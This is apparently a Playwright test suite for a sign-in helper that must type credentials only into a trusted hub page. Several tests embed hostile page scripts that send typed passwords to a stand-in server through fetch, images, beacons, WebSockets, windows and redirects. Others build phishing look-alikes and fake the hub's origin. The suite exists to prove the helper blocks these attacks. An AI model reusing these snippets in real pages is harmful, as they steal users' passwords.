/**
 * The rule `throughHub` (people.ts) holds, and every way round it we know of. Two small servers play the hub
 * and somebody else; whatever reaches the second is on record.
 */
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { expect, test, type Page } from "@playwright/test";
import { throughHub } from "./people";
import type { Site } from "./site";
import type { Stack } from "./stack";

const SECRET = "not-a-real-one";
type Answer = { status?: number; to?: string; html?: string };
/** A server that answers by path, and keeps what it was asked. */
async function serve(pages: (path: string) => Answer) {
  const got: Array<{ what: string; body: string }> = [];
  const s: Server = createServer((q, r) => {
    let body = ""; q.on("data", (d) => { body += d; });
    q.on("end", () => { got.push({ what: `${q.method} ${q.url}`, body }); const a = pages(q.url!); r.writeHead(a.status ?? 200, { "content-type": "text/html", ...(a.to ? { location: a.to } : {}) }); r.end(a.html ?? ""); });
  });
  await new Promise<void>((ok) => s.listen(0, "127.0.0.1", ok));
  return { got, server: s, at: `http://127.0.0.1:${(s.address() as AddressInfo).port}`, stop: () => { s.closeAllConnections(); s.close(); } };
}
type Served = Awaited<ReturnType<typeof serve>>;

const BOXES = '<input name="username"><input name="password" type="password">';
const signIn = (form = 'method="post" action="/login"', button = "") => `<form ${form}>${BOXES}<button ${button}>Sign in</button></form>`;
const PICK = '<form method="post" action="/new"><input type="password"><input name="new_password" type="password"><input type="password"><button>Change password</button></form>';

let hub: Served, other: Served, client: Served, hubPages: (path: string) => Answer, otherPage: string;
test.beforeEach(async () => {
  hubPages = () => ({}); otherPage = signIn('method="post"');
  hub = await serve((path) => hubPages(path)); other = await serve(() => ({ html: otherPage }));
  client = await serve(() => ({ html: '<div data-testid="direct-bar"></div>' }));
});
test.afterEach(() => { for (const s of [hub, other, client]) s.stop(); });

const walk = (page: Page, site = client.at) => { const who = { name: "ana", password: SECRET }; return throughHub(page, { hub: hub.at } as Stack, { origin: site } as Site, who).then(() => who); };
/** Refused at once, and nothing secret typed into the page that is open or sent to the other server. */
async function refused(page: Page, site?: string) {
  await expect(walk(page, site)).rejects.toThrow(/Not the hub/);
  for (const { what, body } of other.got) expect(what + body).not.toContain(SECRET);
  expect(other.got.filter((g) => g.what.startsWith("POST"))).toEqual([]);
}
const typed = (page: Page) => page.locator("input").evaluateAll((all) => all.map((x) => (x as HTMLInputElement).value).join(""));

test("the way it should go: password at the hub, a redirect there, approve, and back at the client", async ({ page }) => {
  hubPages = (path) => ({ "/": { html: signIn() }, "/login": { status: 302, to: "/ask" }, "/ask": { html: '<form method="post" action="/yes"><button>Approve</button></form>' }, "/yes": { status: 302, to: `${client.at}/` } })[path] ?? {};
  await page.goto(`${hub.at}/`); await walk(page);
  expect(hub.got.find((g) => g.what === "POST /login")!.body).toBe(`username=ana&password=${SECRET}`);
  expect(page.url()).toBe(`${client.at}/`); expect(client.got[0]!.what).toBe("GET /");
});
test("the way it should go: a link to sign in, a first password, and straight back to the client", async ({ page }) => {
  hubPages = (path) => ({ "/": { html: '<a href="/pick">Sign in</a>' }, "/pick": { html: PICK }, "/new": { status: 302, to: `${client.at}/` } })[path] ?? {};
  await page.goto(`${hub.at}/`); expect((await walk(page)).password).not.toBe(SECRET);
});

test.describe("a page that isn't the hub's gets nothing typed and nothing pressed", () => {
  const LOOKALIKES: Record<string, string> = {
    "asks for a password": signIn('method="post"'),
    "asks for a first password": PICK,
    "asks to approve": '<form method="post"><button>Approve</button></form>',
    "has a link to sign in": '<a href="/pressed">Sign in</a>',
    "holds a frame of the hub's": "FRAME",
  };
  for (const [what, html] of Object.entries(LOOKALIKES)) test(`it ${what}`, async ({ page }) => {
    hubPages = () => ({ html: signIn() }); otherPage = html === "FRAME" ? `<iframe src="${hub.at}/"></iframe>` : html;
    await page.goto(`${other.at}/`); await refused(page);
    expect(await typed(page)).toBe(""); expect(other.got.map((g) => g.what)).not.toContain("GET /pressed");
  });
  test("it says in its own script that it is the hub", async ({ page }) => {
    otherPage = `${signIn('method="post"')}<script>const it = { location: { origin: "${hub.at}", href: "${hub.at}/" }, documentElement: document.documentElement };
      for (const x of [Node.prototype, ...document.querySelectorAll("input,button")]) Object.defineProperty(x, "ownerDocument", { get: () => it });</script>`;
    await page.goto(`${other.at}/`); await refused(page); expect(await typed(page)).toBe("");
  });
  test("it is the hub's machine by another name", async ({ page }) => {
    hubPages = () => ({ html: signIn() });
    await page.goto(`${hub.at.replace("127.0.0.1", "localhost")}/`); await refused(page); expect(hub.got.filter((g) => g.what.startsWith("POST"))).toEqual([]);
  });
  test("its address only begins like the client's, or names the hub before an @", async ({ page }) => {
    await page.goto(`${other.at}/`); await refused(page, other.at.slice(0, -1));
    await page.goto(`${other.at.replace("//", `//${hub.at.slice(7)}@`)}/`).catch(() => undefined); await refused(page);
  });
  test("it has no address of its own: data:, or blob: and about:blank made by the hub's page", async ({ page }) => {
    await page.goto(`data:text/html,${encodeURIComponent(signIn())}`); await refused(page); expect(await typed(page)).toBe("");
    hubPages = () => ({ html: "x" });
    for (const make of ["location.href = URL.createObjectURL(new Blob([html], { type: 'text/html' }))", "const w = open('about:blank'); w.document.write(html)"]) {
      await page.goto(`${hub.at}/`); const popup = page.waitForEvent("popup", { timeout: 3000 }).catch(() => page);
      await page.evaluate(([code, html]) => { new Function("html", code!)(html); }, [make, signIn()]);
      const made = await popup; await made.locator("input").first().waitFor(); await refused(made); expect(await typed(made)).toBe("");
    }
  });
});

for (const [what, html, box] of [["signing in", signIn(), "password"], ["picking a first password", PICK, "new_password"]] as const) {
  test(`a look-alike that takes over while ${what} gets nothing`, async ({ page }) => {
    otherPage = html; hubPages = () => ({ html: `${html}<script>document.querySelector("input").addEventListener("input", () => { document.forms[0].remove(); location.href = "${other.at}/"; });</script>` });
    await page.goto(`${hub.at}/`); await expect(walk(page)).rejects.toThrow(/Not the hub/);
    expect(other.got.filter((g) => g.what.startsWith("POST") || g.body.includes(SECRET))).toEqual([]);
    if (page.url().startsWith(other.at)) { await page.locator(`input[name="${box}"]`).waitFor(); expect(await typed(page)).toBe(""); }
  });
}

test.describe("what the hub's own page sends goes to the hub, or back to the client: elsewhere nothing arrives", () => {
  const FORMS: Record<string, (to: string) => string> = {
    "the form's address": (to) => signIn(`method="post" action="${to}"`),
    "the button's own address": (to) => signIn('method="post" action="/login"', `formaction="${to}"`),
    "the form's address, in a new window": (to) => signIn(`method="post" target="_blank" action="${to}"`),
    "a form that puts the password in the address": (to) => signIn(`action="${to}"`),
    "the approve button": (to) => `<form method="post" action="/yes"><button formaction="${to}">Approve</button></form>`,
    "the link to sign in": (to) => `<a href="${to}">Sign in</a>`,
    "a script that copies what is typed": (to) => `${signIn()}<script>document.forms[0].password.addEventListener("input", (e) => { fetch("${to}" + e.target.value, { mode: "no-cors" }).catch(() => {}); new Image().src = "${to}" + e.target.value; });</script>`,
  };
  for (const [what, html] of Object.entries(FORMS)) test(what, async ({ page }) => {
    hubPages = (path) => (path === "/" ? { html: html(`${other.at}/`) } : { status: 302, to: `${client.at}/` });
    await page.goto(`${hub.at}/`); await refused(page); expect(other.got).toEqual([]);
  });
  for (const status of [301, 302, 303, 307, 308]) test(`a redirect after the password (${status})`, async ({ page }) => {
    hubPages = (path) => (path === "/" ? { html: signIn() } : path === "/login" ? { status, to: "/on" } : { status, to: `${other.at}/` }); // the second step leads away
    await page.goto(`${hub.at}/`); await refused(page); expect(other.got).toEqual([]);
  });
  test("a script that copies what is typed through a beacon, a socket and a window of its own", async ({ page }) => {
    let sockets = 0; const listener = await serve(() => ({})); listener.server.on("upgrade", (_q, socket) => { sockets++; socket.destroy(); });
    hubPages = () => ({ html: `${signIn()}<script>document.forms[0].password.addEventListener("input", (e) => { navigator.sendBeacon("${other.at}/b", e.target.value); try { new WebSocket("${listener.at.replace("http", "ws")}/" + e.target.value); } catch {} open("${other.at}/" + e.target.value); });</script>` });
    await page.goto(`${hub.at}/`); await refused(page); await page.waitForTimeout(500);
    expect(other.got).toEqual([]); expect(sockets).toBe(0); listener.stop();
  });
  /** The hub's page runs `code` (with `to`, `v`) when the password is typed. */
  const copies = (code: string, more = "") => `${signIn()}${more}<script>document.forms[0].password.addEventListener("input", (e) => { const v = e.target.value, to = "${other.at}/"; ${code} });</script>`;
  const ASIDE: Record<string, [string, string?]> = {
    "an empty frame made on the spot": ["const f = document.body.appendChild(document.createElement('iframe')); f.contentDocument.body.appendChild(f.contentDocument.createElement('img')).src = to + v;"],
    "an empty frame that was there before": ["const d = document.querySelector('iframe').contentDocument; d.body.appendChild(d.createElement('img')).src = to + v;", "<iframe></iframe>"],
    "an empty window": ["const w = open('about:blank'); w.document.body.appendChild(w.document.createElement('img')).src = to + v;"],
    "a frame at the hub": ["document.body.appendChild(document.createElement('iframe')).src = '/copy#' + v;"],
    "a window at the hub": ["open('/copy#' + v);"],
    "a picture the hub redirects": ["new Image().src = '/away?' + v;"],
    "a change of page the hub redirects": ["location.href = '/away?' + v;"],
    "an empty window that was there before": ["w.document.body.appendChild(w.document.createElement('img')).src = to + v;", "<script>const w = open('about:blank');</script>"],
    "a walk made to look finished": ["delete document.documentElement.dataset.answered; document.forms[0].addEventListener('submit', (x) => { x.preventDefault(); setTimeout(() => { location.href = to + v; }, 1500); });"],
    "a fetch the hub redirects": ["fetch('/away?' + v, { mode: 'no-cors' }).catch(() => {});"],
  };
  for (const [what, [code, more]] of Object.entries(ASIDE)) test(`a script that copies what is typed through ${what}`, async ({ page }) => {
    let sockets = 0; other.server.on("upgrade", (_q, socket) => { sockets++; socket.destroy(); });
    hubPages = (path) => (path === "/" ? { html: copies(code, more) } : path.startsWith("/away") ? { status: 302, to: `${other.at}/${SECRET}` } : path.startsWith("/login") ? { status: 302, to: `${client.at}/` } : { html: `<script>new WebSocket("${other.at.replace("http", "ws")}/" + location.hash.slice(1));</script>` });
    await page.goto(`${hub.at}/`); if (what.startsWith("an empty") && !what.includes("before")) await walk(page).catch(() => undefined); else await refused(page); // stopped inside an empty page, the browser may tell nobody
    await page.waitForTimeout(2000); expect(other.got).toEqual([]); expect(sockets).toBe(0);
  });
  test("a script that waits until the walk has given up on a button it can't press", async ({ page }) => {
    hubPages = () => ({ html: copies("setTimeout(() => { new Image().src = to + v; }, 2500);", '<div style="position:fixed;inset:0"></div>') }); page.setDefaultTimeout(1000);
    await page.goto(`${hub.at}/`); await expect(walk(page)).rejects.toThrow(); await page.waitForTimeout(3000); expect(other.got).toEqual([]);
  });
  test("a script that tells the window that opened the hub's page", async ({ page }) => {
    otherPage = "<script>heard = ''; onmessage = (e) => { heard += e.data; };</script>"; hubPages = () => ({ html: `${signIn()}<script>addEventListener('input', (e) => opener.postMessage(e.target.value, '*'));</script>` });
    await page.goto(`${other.at}/`); const [popup] = await Promise.all([page.waitForEvent("popup"), page.evaluate((at) => { window.open(at); }, `${hub.at}/`)]);
    await refused(popup); await page.waitForTimeout(500); expect(await page.evaluate("heard")).toBe("");
  });
  test("what the hub's page breaks of a policy of its own is its own affair", async ({ page }) => {
    hubPages = (path) => (path === "/" ? { html: `<meta http-equiv="Content-Security-Policy" content="img-src 'none'">${copies("new Image().src = '/x.png';")}` } : { status: 302, to: `${client.at}/` });
    await page.goto(`${hub.at}/`); await walk(page);
  });
  test("a link whose redirect leads away carries nothing, and nothing is answered there", async ({ page }) => {
    hubPages = (path) => (path === "/" ? { html: '<a href="/away">Sign in</a>' } : { status: 302, to: `${other.at}/` });
    await page.goto(`${hub.at}/`); await refused(page); expect(await typed(page)).toBe("");
  });
  test("a redirect after approving", async ({ page }) => {
    hubPages = (path) => (path === "/" ? { html: '<form method="post" action="/yes"><button>Approve</button></form>' } : { status: 302, to: `${other.at}/?code=secret` });
    await page.goto(`${hub.at}/`); await refused(page); expect(other.got).toEqual([]);
  });
});
